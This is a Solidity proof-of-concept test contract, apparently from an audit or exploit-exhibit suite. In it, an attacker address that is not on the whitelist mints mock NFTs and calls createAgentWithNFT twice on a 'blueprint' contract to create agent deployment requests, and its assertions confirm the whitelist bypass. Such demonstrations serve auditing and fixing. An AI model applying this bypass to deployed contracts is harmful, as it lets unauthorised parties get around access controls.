// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_278_L00_r4 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = vm.addr(0xBAD);
        _attacker(attacker);

        // owner configures NFT contract
        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(attacker, 1);
        nft.mint(attacker, 2);

        assertFalse(blueprint.isWhitelistUser(attacker), "attacker should not be whitelisted");

        _createAgentWithNFT(attacker, keccak256("bypass1"), 1, "nonWhitelistedCreatesAgent1");
        assertTrue(blueprint.getLatestDeploymentRequestID(attacker) != bytes32(0), "no request1");
        assertFalse(blueprint.isWhitelistUser(attacker), "whitelist state changed");

        _createAgentWithNFT(attacker, keccak256("bypass2"), 2, "nonWhitelistedCreatesAgent2");
        assertTrue(blueprint.getLatestDeploymentRequestID(attacker) != bytes32(0), "no request2");
    }

    function _createAgentWithNFT(address attacker, bytes32 pid, uint256 tokenId, string memory label) private {
        string memory base64Proposal = "proposal";
        string memory serverURL = "app.crestal.network";
        bytes memory data = abi.encodeWithSignature(
            "createAgentWithNFT(bytes32,string,address,string,uint256)",
            pid, base64Proposal, address(0), serverURL, tokenId
        );
        vm.prank(attacker);
        bool ok = _bypass(label, address(blueprint), data);
        assertTrue(ok, "bypass failed");
    }
}

